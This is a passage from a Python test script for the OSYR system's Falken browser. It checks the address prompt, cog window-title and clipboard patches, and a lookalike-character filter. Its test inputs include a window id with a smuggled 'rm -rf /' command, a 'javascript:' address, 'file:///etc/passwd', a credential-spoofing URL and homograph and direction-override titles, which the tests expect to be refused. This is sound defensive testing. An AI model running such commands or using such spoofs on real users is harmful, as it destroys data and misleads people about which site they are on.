              "typed changes nothing", menu == "-p example.org (not secure)   Open or search:" and "pw" not in menu
              and ctrl_l.items.startswith("http://user:pw@example.org:8080/a") and cur == "t1" and got == [],
              (menu, cur, got))
        menu, _, _ = ctrl_l("https://" + "a" * 60 + ".example/\x1b[31m\u202eb", "")
        check("a long site is cut from the left (its registrable end stays); control or non-ASCII characters of the "
              "address are '?'", menu == "-p ..." + ("a" * 60 + ".example")[-37:] + "   Open or search:"
              and "\x1b" not in ctrl_l.items and "\u202e" not in ctrl_l.items and "?[31m" in ctrl_l.items, menu)
        # (from Ctrl+L the prompt runs in the engine's environment, with the browser profile's XDG folders)
        xdg_file = os.path.join(t, "args.xdg")
        for extra, want in (({}, "unset|unset|unset"),
                            ({"FALKEN_BROWSER_HOME_XDG_DATA_HOME": "/home/p/.local/share",
                              "FALKEN_BROWSER_HOME_XDG_CACHE_HOME": ""}, "/home/p/.local/share|unset|unset")):
            subprocess.run(["sh", prompt_path], capture_output=True, timeout=30, env=dict(
                env, FAKE_TYPED="a.example", XDG_RUNTIME_DIR=run_dir, OSYR_WEB_TAB="falken-browser.t2",
                OSYR_WEB_ADDRESS="https://b.example/", FALKEN_BROWSER_TAB="t2", XDG_DATA_HOME="/profile/data",
                XDG_CACHE_HOME="/profile/cache", **extra))
            got_xdg = open(xdg_file).read().strip() if os.path.exists(xdg_file) else ""
            check("from Ctrl+L, osyr browser open gets the person's XDG folders back, not the browser profile's "
                  f"({'kept by the application' if extra else 'the defaults'})", got_xdg == want, got_xdg)
        # (the image's failure of 19 Dec 2026: wmenu died, exit 139, and Ctrl+L showed nothing and said nothing)
        for rc, said in (("139", True), ("1", False)):
            if os.path.exists(os.path.join(t, "args")):
                os.remove(os.path.join(t, "args"))
            r = subprocess.run(["sh", prompt_path], capture_output=True, text=True, timeout=30, env=dict(
                env, FAKE_TYPED="", FAKE_RC=rc, XDG_RUNTIME_DIR=run_dir, OSYR_WEB_TAB="falken-browser.t2",
                OSYR_WEB_ADDRESS="https://b.example/"))
            check(f"a menu that {'fails (exit 139)' if said else 'is left with Esc (exit 1)'} "
                  f"{'is said on stderr (the engine log)' if said else 'says nothing'}, and opens nothing",
                  r.returncode == 0 and ("the menu failed (exit 139)" in r.stderr) == said
                  and "b.example" not in r.stderr and not os.path.exists(os.path.join(t, "args")), r.stderr)
        menu, cur, _ = ctrl_l("javascript:alert(1)", "", tab="falken-browser.t2")
        check("an address that is not a web page says so, and is not offered", menu.startswith("-p NOT A WEB PAGE ")
              and ctrl_l.items == "", (menu, ctrl_l.items))
        menu, cur, got = ctrl_l("https://a.example/", "b.example", tab="falken-browser.t9; rm -rf /")
        check("a window id that is not one of the browser's is ignored (the plain prompt, the current tab as it was)",
              menu == "-p Open or search:" and cur == "t1" and got[:3] == ["browser", "open", "--target=b.example"],
              (menu, cur, got))
        menu, cur, _ = ctrl_l("https://a.example/", "", tab="falken-browser.t7")
        check("a window that is not in the list of tabs changes nothing", cur == "t1", cur)
        # a new tab (Super+T, Ctrl+T, the bar's "+"): osyr-web-prompt --new-tab, the same prompt, empty
        def new_tab(typed, *extra, rc="0", tab="falken-browser.t2", address="https://secret.example/private?x=1"):
            ctrl_l("https://a.example/", "")   # (resets the list: t1 current)
            for f in ("args", "menu", "menu.in"):
                if os.path.exists(os.path.join(t, f)):
                    os.remove(os.path.join(t, f))
            r = subprocess.run(["sh", prompt_path, *extra], capture_output=True, text=True, timeout=30, env=dict(
                env, FAKE_TYPED=typed, FAKE_RC=rc, XDG_RUNTIME_DIR=run_dir, OSYR_WEB_TAB=tab, OSYR_WEB_ADDRESS=address))
            menu = open(os.path.join(t, "menu")).read().strip() if os.path.exists(os.path.join(t, "menu")) else ""
            items = open(os.path.join(t, "menu.in")).read() if os.path.exists(os.path.join(t, "menu.in")) else None
            got = open(os.path.join(t, "args")).read().split("\n") if os.path.exists(os.path.join(t, "args")) else []
            return r, menu, items, json.load(open(tabs_file))["current"], got
        r, menu, items, cur, got = new_tab("news.example", "--new-tab")
        check("a new tab: the prompt is empty (no address offered, even from a browser window: nothing of the window "
              "in it), and what is typed opens in a NEW tab; the current tab is not changed",
              menu == "-p New tab   Open or search:" and items == "" and "secret" not in menu and cur == "t1"
              and got[:5] == ["browser", "open", "--target=news.example", "--new-tab", "--json"], (menu, items, cur, got))
        r, menu, items, cur, got = new_tab("--version", "--new-tab")
        check("a new tab: text that starts with '-' is the text, never an option",
              got[:5] == ["browser", "open", "--target=--version", "--new-tab", "--json"], got)
        r, menu, items, cur, got = new_tab("", "--new-tab", rc="1")
        check("a new tab: Esc opens nothing", r.returncode == 0 and got == [] and r.stderr == "", (got, r.stderr))
        r, menu, items, cur, got = new_tab("x.example", "--new-tab", "https://evil.example")
        r2, menu2, _, _, got2 = new_tab("x.example", "--target=https://evil.example")
        check("the prompt takes no text on its command line (only --new-tab): anything else is refused before the "
              "menu, nothing opened", r.returncode == 2 and r2.returncode == 2 and menu == menu2 == ""
              and got == got2 == [], (r.stderr, r2.stderr))
        check("Super+T opens the prompt for a new tab (a key no other binding takes)",
              "bindsym $mod+t exec osyr-web-prompt --new-tab" in sway
              and len(__import__("re").findall(r"(?mi)^\s*bindsym (--\S+ )*\$mod\+t\b", sway)) == 1)
    sway_text = sway
    check("the page-opened or typed keys of the browser are cog's own: no sway key takes Ctrl+L or the arrows "
          "(Alt+Tab is the only key with Alt alone: the window switcher)",
          not __import__("re").search(r"(?m)^\s*bindsym (--\S+ )*(Ctrl|Control|Mod1(?!\+(Shift\+)?Tab )|Alt|F5)", sway_text)
          and __import__("re").search(r"(?m)^\s*bindsym (--\S+ )*\$mod\+", sway_text))
    cog_title_patch(patch_path=os.path.join(EXT, "cog", "0002-window-title-and-address.patch"))
    cog_bar_file_patch(patch_path=os.path.join(EXT, "cog", "0005-tab-bar-address-file-and-tab-keys.patch"))
    cog_new_tab_patch(patch_path=os.path.join(EXT, "cog", "0006-new-tab-key.patch"))
    cog_basics_patches()
    lookalike_list(patch_path=os.path.join(EXT, "cog", "0002-window-title-and-address.patch"))
    cog_popup_patch(patch_path=os.path.join(EXT, "cog", "0003-page-opened-windows-as-related-views.patch"))
    fdo_surface_feedback_patch()
    post = open(os.path.join(ROOT, "board", "osyr", "post-build.sh")).read()
    check("post-build removes the old WebDriver from the target (an incremental build keeps it)",
          'rm -f "$TARGET_DIR/usr/bin/WPEWebDriver"' in post)
    check("vm-checks check that WPEWebDriver is absent from the image",
          "/usr/bin/WPEWebDriver ]" in open(os.path.join(ROOT, "tests", "vm-checks.sh")).read())
    hw = open(os.path.join(OVERLAY, "bin", "osyr-hwtest")).read()
    check("osyr-hwtest opens its pages in new tabs (all through open_page) and closes only its own",
          hw.count('"--new-tab"') == 1 and hw.count('"browser", "open"') == 1 and hw.count("open_page(") >= 4
          and "def falken_tabs(keep)" in hw and "falken_tabs()" not in hw)
    check("osyr-hwtest's cookie has a name of its own at every run", "osyr_hwtest_{os.getpid()}" in hw)
    hwtest_first_start()
    from osyr import drive
    check("osyr app type refuses the browser's windows", drive.__dict__.get("TERMINAL") is not None and
          "falken-" in open(drive.__file__).read())
    cc = shutil.which("cc") or shutil.which("gcc")
    if not cc:
        print("(no C compiler here: the extension's refusals are not tested)")
        return
    with tempfile.TemporaryDirectory() as t:
        for f in ("policy.c", "policy.h", "test_policy.c"):
            shutil.copy(os.path.join(EXT, "src", f), t)
        p = subprocess.run(f"{cc} -Wall -Wextra -Werror -O2 -o test_policy test_policy.c policy.c && ./test_policy",
                           shell=True, cwd=t, capture_output=True, text=True, timeout=120)
        check("the extension's refusals (policy.c)", p.returncode == 0, p.stdout[-800:] + p.stderr[-800:])
        p = subprocess.run(f"{cc} -g -fsanitize=address,undefined -fno-sanitize-recover=undefined "
                           "-fno-omit-frame-pointer -o test_policy_san test_policy.c policy.c && ./test_policy_san",
                           shell=True, cwd=t, capture_output=True, text=True, timeout=180,
                           env=dict(os.environ, UBSAN_OPTIONS="halt_on_error=1"))
        check("the extension's refusals under ASan and UBSan", p.returncode == 0, p.stdout[-800:] + p.stderr[-800:])
    # The tab bar's own code that reads a stranger's bytes (titles, cog's files, the strip's copy) and orders the tabs;
    # whether memory is short (sleeping tabs, 14.12)
    tabbar = os.path.join(ROOT, "package", "falken-tabbar", "src")
    with tempfile.TemporaryDirectory() as t:
        for test, srcs, said in (("test_text", ["test_text.c", "text.c"], "ok text"),
                                 ("test_strip", ["test_strip.c", "strip.c", "text.c"], "ok strip"),
                                 ("test_mem", ["test_mem.c", "mem.c"], "ok mem")):
            for extra in ([], ["-fsanitize=address,undefined", "-fno-sanitize-recover=undefined"]):
                exe = os.path.join(t, test + ("_san" if extra else ""))
                p = subprocess.run([cc, "-std=gnu11", "-Wall", "-Wextra", "-Werror", "-Wno-unused-parameter", "-g", "-O1",
                                    *extra, "-o", exe, *[os.path.join(tabbar, f) for f in srcs]],
                                   capture_output=True, text=True, timeout=180)
                if p.returncode == 0:
                    p = subprocess.run([exe], capture_output=True, text=True, timeout=120,
                                       env=dict(os.environ, UBSAN_OPTIONS="halt_on_error=1"))
                check(f"the tab bar's {test}{' under ASan and UBSan' if extra else ''}",
                      p.returncode == 0 and said in p.stdout, p.stdout[-800:] + p.stderr[-800:])


def cog_title_patch(patch_path):
    """cog's second patch: the window's title, and Ctrl+L. The title code is compiled apart with a stand-in for the
    engine's view (tests/data/cog_title_test.c) when GLib's development files are here."""
    patch = open(patch_path).read()
    mk = open(os.path.join(ROOT, "external.mk")).read()
    check("cog gets the window-title patch (every *.patch of the folder, in order)",
          "$(APPLY_PATCHES) $(@D) $(BR2_EXTERNAL_OSYR_PATH)/package/falken-browser-ext/cog \\*.patch" in mk)
    added = [l[1:] for l in patch.split("\n") if l.startswith("+") and not l.startswith("+++")]
    code = "\n".join(added)
    check("the patch touches only cog's Wayland platform", [l for l in patch.split("\n") if l.startswith("+++ ")]
          == ["+++ b/platform/wayland/cog-platform-wl.c"])
    check("only windows of the Falken browser (application id falken-browser.*) change: title, Ctrl+L",
          'g_str_has_prefix(id, "falken-browser.")' in code
          and "keysym == XKB_KEY_l && osyr_is_falken_browser()" in code
          and "osyr_is_falken_browser() ? \"[no site]\" : COG_DEFAULT_APPNAME" in code)
    check("the title and the address come from the view (the engine), and the title is set on both changes",
          "webkit_web_view_get_uri(view)" in code and "webkit_web_view_get_title(view)" in code
          and '"notify::title"' in code and '"notify::uri"' in code and "xdg_toplevel_set_title(win_data.xdg_toplevel, title)" in code)
    # (19 Dec 2026, the owner's laptop: "gmail.com | Log in to Contabo": the site was the address asked for, the page
    # still the old one. webkit_web_view_get_uri() is the address asked for from the start of a load)
    wt = code[code.index("osyr_window_title(const char *uri"):code.index("static bool\nosyr_same_origin")]
    check("the site is the address of the page the view has committed: taken when a load commits, an address change "
          "with no load only within the same origin; the title and Ctrl+L read it; every load step updates the title",
          "webkit_web_view_get_uri" not in wt and "event == WEBKIT_LOAD_COMMITTED" in code
          and '"load-changed", G_CALLBACK(osyr_on_load_changed)' in code
          and "osyr_window_title(osyr_view_address(view), webkit_web_view_get_title(view))" in code
          and "const char *uri = osyr_view_address(view);" in code
          and "osyr_same_origin(committed, uri) ? uri : committed" in code)
    check("a prompt that does not start or fails is said in the engine log (its stderr is cog's)",
          "G_SPAWN_STDERR_TO_DEV_NULL" not in code and "did not start: %s" in code
          and "the address prompt ended with wait status" in code)
    wm = open(os.path.join(ROOT, "board", "osyr", "patches", "wmenu", "0001-keyboard-without-keymap.patch")).read()
    wm_added = "\n".join(l[1:] for l in wm.split("\n") if l.startswith("+") and not l.startswith("+++"))
    check("wmenu ignores keys and modifiers until a keymap comes (no crash when the keyboard that started it is "
          "gone), and the patch is applied", wm_added.count("if (!keyboard->state) {") == 2
          and "if (format != WL_KEYBOARD_KEYMAP_FORMAT_XKB_V1) {" in wm_added
          and "WMENU_POST_PATCH_HOOKS += WMENU_OSYR_KEYMAP" in open(os.path.join(ROOT, "external.mk")).read())
    check("Ctrl+L passes the engine's address and this window's id in the environment, never as arguments",
          '"OSYR_WEB_ADDRESS", uri' in code and '"OSYR_WEB_TAB"' in code and 'argv[] = {(gchar *) "osyr-web-prompt", NULL}' in code)
    pc = shutil.which("pkg-config")
    cc = shutil.which("cc") or shutil.which("gcc")
    flags = subprocess.run([pc, "--cflags", "--libs", "gio-2.0"], capture_output=True, text=True).stdout.split() \
        if pc else []
    if not (cc and flags):
        print("(no C compiler or GLib here: the window title code is not compiled)")
        return
    i = code.index("/*\n * OSYR: the Falken browser's window shows")
    j = code.index("static const char *\nosyr_view_address")
    with tempfile.TemporaryDirectory() as t:
        with open(os.path.join(t, "title_code.inc"), "w") as fh:
            fh.write(code[i:j])
        shutil.copy(os.path.join(ROOT, "tests", "data", "cog_title_test.c"), t)
        p = subprocess.run([cc, "-Wall", "-Wextra", "-Werror", "-Wno-unused-function", "-I.", "cog_title_test.c", "-o",
                            "tt", *flags], cwd=t, capture_output=True, text=True, timeout=120)
        check("the window title code compiles", p.returncode == 0, p.stderr[-800:])
        if p.returncode:
            return
        pages = [("https://claude.ai/login", "Sign in"),
                 ("http://example.org/", "Hi | paypal.com \u2014 x"),
                 ("https://evil.com@good.org:8443/x", "\u202egnp.exe"),
                 ("https://xn--pypal-4ve.com/", "  A   B  "),
                 ("about:blank", ""), ("file:///etc/passwd", "x"), ("", ""), ("https://a.example/", ""),
                 ("https://a.example/", "x" * 200), ("https://caf\u00e9.example/", "t"), ("https://a.example/", "a\x07b"),
                 ("https://" + "s" * 50 + ".example.com/", "t"), ("https://a.example/", "\uff50\uff41\uff59\uff0f\u00e9 \u2502 bank.com"),
                 ("data:text/html,x", "x"), ("https://a.example/", "Caf\u00e9 & cr\u00e8me: 50% <off>"),
                 ("https://a.example/", "[bank.com] Sign in"),
                 ("https://a.example/", "\u531abank.com\u30b3 Sign in"), ("https://a.example/", "\u2f15bank\u2f15"),
                 ("https://a.example/", "\u1455bank\u1450 \u5182x\u51f5"), ("https://a.example/", "\u3137bank\u3137 \uc548\ub155"),
                 ("https://a.example/", "\u6771\u4eac \u30ab\u30d5\u30a7 \u5317\u4eac"),
                 ("https://a.example/", "bank.com \ua78f Sign in \u02d1 x \u30fb y \u16c1 z")]
        events = [("", "C", "https://a.example/x"), ("https://a.example/x", "U", "https://b.example/"),
                  ("https://a.example/x", "U", "https://a.example/y#z"), ("https://a.example/x", "U", "http://a.example/x"),
                  ("https://a.example/x", "U", "https://a.example:444/x"), ("https://a.example/x", "C", "https://b.example/"),
                  ("", "U", "https://b.example/")]
        out = subprocess.run(["./tt"], cwd=t, input="".join(f"{u}\t{ti}\n" if ti or u else "\n" for u, ti in pages)
                             + "".join(f"@\t{c}\t{e}\t{u}\n" for c, e, u in events),
                             capture_output=True, text=True, timeout=30).stdout.split("\n")
        want = ["[claude.ai] Sign in",
                "[example.org (not secure)] Hi paypal.com x",
                "[good.org] gnp.exe", "[xn--pypal-4ve.com] A B",
                "[no site]", "[no site]", "[no site]", "[a.example]",
                "[a.example] " + "x" * 60, "[xn--caf-dma.example] t", "[a.example] a b",
                "[\u2026" + ("s" * 50 + ".example.com")[-39:] + "] t", "[a.example] pay/\u00e9 bank.com",
                "[no site]", "[a.example] Caf\u00e9 & cr\u00e8me: 50 off", "[a.example] bank.com Sign in",
                "[a.example] bank.com Sign in", "[a.example] bank", "[a.example] bank x", "[a.example] bank \uc548\ub155",
                "[a.example] \u6771\u4eac \u30ab\u30d5\u30a7 \u5317\u4eac", "[a.example] bank.com Sign in x y z"]
        check("the title: the real site first, in brackets (a long one cut from the left), (not secure) inside them for "
              "http, then the page's title normalised and reduced to letters, digits and plain punctuation, cut to 60; "
              "no site says so: a page cannot write a bracket (nor a letter drawn like one), a dash, a direction mark "
              "or a site in front; ordinary CJK, kana and Hangul stay",
              out[:len(want)] == want, [(a, b) for a, b in zip(out, want) if a != b])
        want_ev = ["https://a.example/x", "https://a.example/x", "https://a.example/y#z", "https://a.example/x",
                   "https://a.example/x", "https://b.example/", "(none)"]
        got_ev = out[len(want):len(want) + len(want_ev)]
        check("the address the window names moves to another site only when a load commits there (an address asked "
              "for, or on its way, never names the window)", got_ev == want_ev, list(zip(got_ev, want_ev)))


def patch_code(patch_path):
    return "\n".join(l[1:] for l in open(patch_path).read().split("\n") if l.startswith("+") and not l.startswith("+++"))


def cog_bar_file_patch(patch_path):
    """cog's patch 0005: the tab bar's file, written by the plain C between its markers; compiled apart with the
    bar's own reader (tests/data/cog_bar_file_test.c), with ASan and UBSan when the compiler has them."""
    code = patch_code(patch_path)
    tabbar = os.path.join(ROOT, "package", "falken-tabbar", "src")
    check("0005 writes the engine's pid in the bar's file (the bar takes a window for a tab only with that pid)",
          '"falken-browser-bar 1\\npid %ld\\nview %s\\n", (long) getpid()' in code, "")
    check("0005: what keeps a tab awake (BROWSER-PLAN 14.12) from the engine's own state: sound playing in any view, "
          "a key typed into the view on show until its next committed load, a page's window, the launcher's mark",
          "webkit_web_view_is_playing_audio(v)" in code and '"notify::is-playing-audio"' in code
          and "event == WEBKIT_LOAD_COMMITTED && g_object_get_data(G_OBJECT(view), \"osyr-typed\")" in code
          and "osyr_note_typed(keysym, unicode);" in code and "if (s_n_views > 1)\n        keep |= OSYR_KEEP_POPUP;" in code
          and 'g_object_get_data(G_OBJECT(app), "osyr-cert-kept")' in code)
    cert = os.path.join(os.path.dirname(patch_path), "0007-launcher-certificate-kept-mark.patch")
    cpatch = open(cert).read()
    ccode = patch_code(cert)
    check("0007 touches only cog's launcher, after 0006; marks the application when a certificate yes is kept and "
          "takes the mark away when the vault locked",
          [l for l in cpatch.split("\n") if l.startswith("+++ ")] == ["+++ b/launcher/cog-launcher.c"]
          and "after 0001 to 0006" in cpatch and ccode.count("osyr_cert_kept_changed(); /* OSYR (0007) */") == 2
          and 'g_object_set_data(G_OBJECT(app), "osyr-cert-kept",' in ccode
          and "g_hash_table_size(s_certs.allowed) ? GINT_TO_POINTER(1) : NULL" in ccode)
    cc = shutil.which("cc") or shutil.which("gcc")
    if not cc:
        print("(no C compiler here: the bar file writer is not compiled)")
        return
    i, j = code.index("/* OSYR-BAR-FILE-BEGIN */"), code.index("/* OSYR-BAR-FILE-END */")
    for extra in ([], ["-fsanitize=address,undefined", "-fno-sanitize-recover=undefined"]):
        with tempfile.TemporaryDirectory() as t:
            with open(os.path.join(t, "bar_file_code.inc"), "w") as fh:
                fh.write(code[i:j])
            run = os.path.join(t, "run")
            os.mkdir(run, 0o700)
            p = subprocess.run([cc, "-std=gnu11", "-Wall", "-Wextra", "-Werror", "-g", *extra, "-I", t, "-I", tabbar,
                                "-o", os.path.join(t, "bft"), os.path.join(ROOT, "tests", "data", "cog_bar_file_test.c"),
                                os.path.join(tabbar, "text.c")], capture_output=True, text=True, timeout=120)
            if p.returncode and extra:
                print("(this compiler has no sanitizers: the bar file writer ran without them)")
                continue
            check(f"0005's writer compiles{' with ASan and UBSan' if extra else ''}", p.returncode == 0, p.stderr[-800:])
            if p.returncode:
                return
            r = subprocess.run([os.path.join(t, "bft"), run], capture_output=True, text=True, timeout=60)
            check(f"0005's writer and the bar's reader agree: format, pid, modes, links, cut, names"
                  f"{' (ASan, UBSan)' if extra else ''}", r.returncode == 0 and "ok bar file" in r.stdout,
                  r.stdout[-800:] + r.stderr[-800:])


def cog_basics_patches():
    """cog's patches 0008 to 0010 (BROWSER-PLAN 15): selection, the desktop's clipboard, a page's file chooser. Their
    behaviour is tested in the real engine by tests/cog_basics_engine.py; here, what they must and must not do."""
    def one(name, after):
        path = os.path.join(EXT, "cog", name)
        patch = open(path).read()
        check(f"{name[:4]} touches only cog's Wayland platform, after {after}",
              [l for l in patch.split("\n") if l.startswith("+++ ")] == ["+++ b/platform/wayland/cog-platform-wl.c"]
              and f"after 0001 to {after}" in patch, name)
        return patch_code(path)
    c8 = one("0008-pointer-buttons-and-modifiers.patch", "0007")
    check("0008: the held buttons as WebKit reads them, with the keyboard's modifiers; the enter event's place",
          "return osyr_buttons_held | xkb_data.modifiers;" in c8
          and "osyr_buttons_held |= osyr_button_bit(button);" in c8 and "case 1: /* (BTN_LEFT, made 1 below) */"
          in c8 and "wl_data.pointer.x = wl_fixed_to_int(fixed_x);" in c8)
    check("0008: the held buttons forgotten when the pointer enters or leaves the window (a release it never saw)",
          c8.count("osyr_buttons_held = 0;") == 2)
    c9 = one("0009-desktop-clipboard.patch", "0008")
    check("0009: a paste only from the compositor's key events, in the Falken browser's tab on show; the key itself "
          "not sent to the page", "if (osyr_clip_is_paste(keysym, xkb_data.modifiers)) {" in c9
          and "if (dropped || osyr_clip_before_paste()) {" in c9 and "state == WL_KEYBOARD_KEY_STATE_PRESSED && osyr_clip_on_show_is_browser()" in c9
          and "return osyr_is_falken_browser() && osyr_view_on_show() != NULL;" in c9)
    check("0009: the desktop's clipboard goes to the web extension as a user message, never into the pasteboard "
          "(no engine paste any more)", '"osyr-paste-text"' in c9 and '"osyr-paste-image"' in c9
          and "osyr_clip_pasteboard_set(bytes" not in c9 and "osyr_clip_clear_now" not in c9
          and "wpe_view_backend_dispatch_keyboard_event(wpe_view_data.backend, &p->key)" not in c9)
    check("0009: the tab's own copy pasted back as a string of exactly its length (its bytes have no nul after them)",
          "g_variant_new_string(d)" not in c9 and c9.count("g_autofree char *str = g_strndup(d, len);") == 2)
    check("0009: one paste at a time: the key's repeats and a press while one is on its way are dropped; the held key "
          "forgotten on release and when the keyboard leaves",
          "bool dropped = osyr_paste_key == key || osyr_clip.paste_busy;" in c9
          and "if (state != WL_KEYBOARD_KEY_STATE_PRESSED && key == osyr_paste_key)" in c9
          and "osyr_paste_key = 0; /* OSYR (0009): its release goes elsewhere */" in c9
          and "osyr_clip.paste_busy = false;" in c9)
    check("0009: the clipboard's sender: errno read only after a failed write, and a reader that never drains it given "
          "up (its pipe closed) after 10 s",
          "(w < 0 && (errno == EAGAIN || errno == EINTR))" in c9
          and "s->timeout_id = g_timeout_add_seconds(10, osyr_clip_send_give_up, s);" in c9
          and "close(s->fd);" in c9)
    check("0009: limits: text 4 MiB and UTF-8, a picture 16 MiB with the PNG signature, a time limit on reading",
          "#define OSYR_CLIP_TEXT_MAX  (4u << 20)" in c9 and "#define OSYR_CLIP_IMAGE_MAX (16u << 20)" in c9
          and "g_utf8_validate(d, (gssize) len, NULL)" in c9 and "0x89, 'P', 'N', 'G'" in c9
          and "osyr_clip_receive(text_types[i], OSYR_CLIP_TEXT_MAX, 1000, &why)" in c9)
    check("0009: the page's copy goes out only after the person's copy key, Enter, Space or click: the first write "
          "within 10 s (21 Dec 2026: 1 s was too short for a busy page), the pasteboard emptied before",
          "#define OSYR_CLIP_WAIT_MS   10000" in c9 and "osyr_clip.watch_left = OSYR_CLIP_WAIT_MS / OSYR_CLIP_TICK_MS;" in c9
          and "g_timeout_add(OSYR_CLIP_TICK_MS, osyr_clip_watch_tick, NULL)" in c9
          and "if (!osyr_clip_take() && --osyr_clip.watch_left > 0)" in c9
          and "osyr_clip_gesture_start();" in c9 and "if (state && osyr_clip_on_show_is_browser())" in c9
          and "osyr_clip_watch_start(OSYR_CLIP_BY_CLICK);" in c9
          and "osyr_clip_watch_start(copy ? OSYR_CLIP_BY_KEY : OSYR_CLIP_BY_CLICK);" in c9
          and "return modifiers == 0 && (keysym == XKB_KEY_Return" in c9)
    check("0009: a page's copy after a click is text only and at most 100000 characters",
          "#define OSYR_CLIP_CLICK_MAX 100000" in c9 and "html = NULL; /* (a page's button: text only) */" in c9
          and "g_utf8_strlen(d, (gssize) len) > OSYR_CLIP_CLICK_MAX" in c9)
    check("0009: a write at any other moment never goes out (said in the log at the next gesture)",
          'g_message("Clipboard: a copy by the page outside the person\'s click or copy key, not taken");' in c9)
    check("0009: the notice of a copy after a click says only 'Copied from <site>' (the window title's site, from the "
          "committed address), through the session bus, each in the place of the last",
          'g_strdup_printf("Copied from %s", site && strcmp(site, "?") ? site : "a page")' in c9
          and "osyr_site_of(osyr_view_address(view), &secure)" in c9 and '"OSYR browser", osyr_clip.notice_id' in c9
          and "if (by == OSYR_CLIP_BY_CLICK)\n        osyr_clip_notice(site);" in c9)
    import re as _re
    logs9 = _re.findall(r'g_message\("([^"]*)"', c9)
    check("0009: the log's words are fixed (never the clipboard's content)",
          logs9 and all("%s" not in m or m in ("Clipboard: %s pasted into the page",
                                                "Clipboard: %s not pasted: the page did not take it",
                                                "Clipboard: %s not pasted: no place in the page has the focus",
                                                "Clipboard: text not pasted: %s", "Clipboard: image not pasted: %s",
                                                # (the page's site, from osyr_site_of: the window title's)
                                                "Clipboard: the page's copy not taken: too big (%s)",
                                                "Clipboard: the page's copy not taken: not UTF-8 (%s)",
                                                "Clipboard: the page's copy not taken: more than %d characters after a "
                                                "click (%s)",
                                                "Clipboard: text copied from the page (%s, %s)")
                        for m in logs9) and "g_message(\"Clipboard: text not pasted: %s\", why)" in c9, logs9)
    c10 = one("0010-file-chooser.patch", "0009")
    check("0010: run-file-chooser answered by osyr-file-pick, fixed words on its command line, the tab on show only, "
          "one at a time", '"run-file-chooser", G_CALLBACK(osyr_on_file_chooser)' in c10
          and 'g_strdup("osyr-file-pick")' in c10 and 'g_strdup("--multiple")' in c10
          and "if (osyr_pick.request || view != osyr_view_on_show()) {" in c10
          and "g_spawn_command_line" not in c10 and "/bin/sh" not in c10)
    check("0010: only absolute paths of regular files, at most 100, nul-ended; anything else cancels; the log counts",
          "#define OSYR_PICK_MAX_FILES 100" in c10 and "path[0] != '/'" in c10 and "!S_ISREG(st.st_mode)" in c10
          and "webkit_file_chooser_request_cancel(osyr_pick.request);" in c10
          and '"Files: %u chosen by the person, given to the page", files->len - 1' in c10
          and _re.findall(r'g_message\("[^"]*%s[^"]*"', c10) == ['g_message("Files: a chooser not opened (%s)"']
          and 'osyr_pick.request ? "one is open already" : "not on show"' in c10)
    check("0010: work not sent keeps the tab awake: a file given to the page, and the extension's osyr-form-touched",
          "osyr_note_form_work(osyr_pick.view);" in c10 and '"osyr-form-touched"' in c10
          and '"user-message-received", G_CALLBACK(osyr_on_view_message)' in c10)
    ext = open(os.path.join(EXT, "src", "extension.c")).read()
    check("the web extension takes the paste only from cog's user messages, in its isolated world of the frame that "
          "has the focus (any site); none: 'nowhere'", '"user-message-received", G_CALLBACK(on_user_message), ps' in ext
          and "g_autoptr(WebKitFrame) frame = focused_frame(ps);" in ext
          and "document.hasFocus() && !(document.activeElement" in ext
          and 'said = !g_strcmp0(got, "elsewhere") ? "nowhere"' in ext and "len <= PASTE_TEXT_MAX" in ext)
    check("the web extension: work not sent told to cog once per document, from trusted input and change events in "
          "every frame and from a field the assistant or the vault filled",
          "if (said || !e.isTrusted || typeof told !== 'function') return;" in ext
          and '"osyr-form-touched"' in ext and "remember_frame(ps, frame);" in ext
          and "(req.op === 'fill' || req.op === 'autofill') && typeof TOUCHED === 'function'"
          in open(os.path.join(EXT, "src", "reader.js")).read())
    sh = open(os.path.join(OVERLAY, "bin", "osyr-file-pick")).read()
    check("osyr-file-pick: zones' hidden places, no dot names, the home and the person's USB disks only, a "
          "confirmation with the full path", "zones.hidden(real)" in sh and 'part.startswith(".")' in sh
          and "/run/media/" in sh and "Send this file to the page" in sh and '"    {p}"' in sh)


def cog_new_tab_patch(patch_path):
    """cog's patch 0006: Ctrl+T in the browser's windows starts osyr-web-prompt --new-tab, with nothing of the
    window's (its id, its address) in the prompt's environment"""
    patch = open(patch_path).read()
    code = patch_code(patch_path)
    check("0006 touches only cog's Wayland platform, after 0005",
          [l for l in patch.split("\n") if l.startswith("+++ ")] == ["+++ b/platform/wayland/cog-platform-wl.c"]
          and "after 0001 to 0005" in patch)
    check("0006: Ctrl+T (exactly Ctrl, the key t), the Falken browser's windows only, from the platform's own key "
          "handler (the compositor's key events: a page cannot send it)",
          "if (modifiers == wpe_input_keyboard_modifier_control && keysym == XKB_KEY_t && osyr_is_falken_browser()) {"
          "\n        osyr_ask_new_tab();\n        return true;" in code)
    check("0006: the prompt is started with fixed words (no shell), without the window's id and address",
          '{(gchar *) "osyr-web-prompt", (gchar *) "--new-tab", NULL}' in code
          and 'g_environ_unsetenv(env, "OSYR_WEB_TAB")' in code and 'g_environ_unsetenv(env, "OSYR_WEB_ADDRESS")' in code
          and "g_spawn_command_line" not in code and "/bin/sh" not in code)


def lookalike_list(patch_path):
    """The letters drawn like a bracket, a bar or the bar's dot: one list, the same bytes in cog's 0002 (the window
    title) and in the bar (package/falken-tabbar/src/lookalike.h); both copies compiled and run on every code
    point."""
    code = patch_code(patch_path)
    mine = open(os.path.join(ROOT, "package", "falken-tabbar", "src", "lookalike.h")).read()
    def block(text):
        a, b = text.find("/* OSYR-LOOKALIKE-BEGIN */"), text.find("/* OSYR-LOOKALIKE-END */")
        return text[a:b] if a >= 0 and b > a else None
    check("the lookalike list is the same in cog's 0002 and in the tab bar", block(code) and block(code) == block(mine))
    check("0002's title drops them (the shared list, in osyr_clean_title)",
          "if (letter && osyr_lookalike(u))" in code and "osyr_bracket_like" not in code)
    cc = shutil.which("cc") or shutil.which("gcc")
    if not cc or not block(code):
        return
    with tempfile.TemporaryDirectory() as t:
        with open(os.path.join(t, "a.c"), "w") as fh:
            fh.write(block(code).replace("osyr_lookalike", "from_cog") + "\n" + block(mine) + "\n" + """
#include <stdio.h>
int main(void) {
    unsigned long want[] = {0xA78F, 0x02D1, 0x16EB, 0x30FB, 0x00B7, 0x2022, 0x01C0, 0x30B3, 0x1427, 0x3137};
    for (unsigned long u = 0; u <= 0x10FFFF; u++)
        if (from_cog(u) != osyr_lookalike(u)) { printf("differ %lx\\n", u); return 1; }
    for (unsigned i = 0; i < sizeof want / sizeof want[0]; i++)
        if (!osyr_lookalike(want[i])) { printf("missing %lx\\n", want[i]); return 1; }
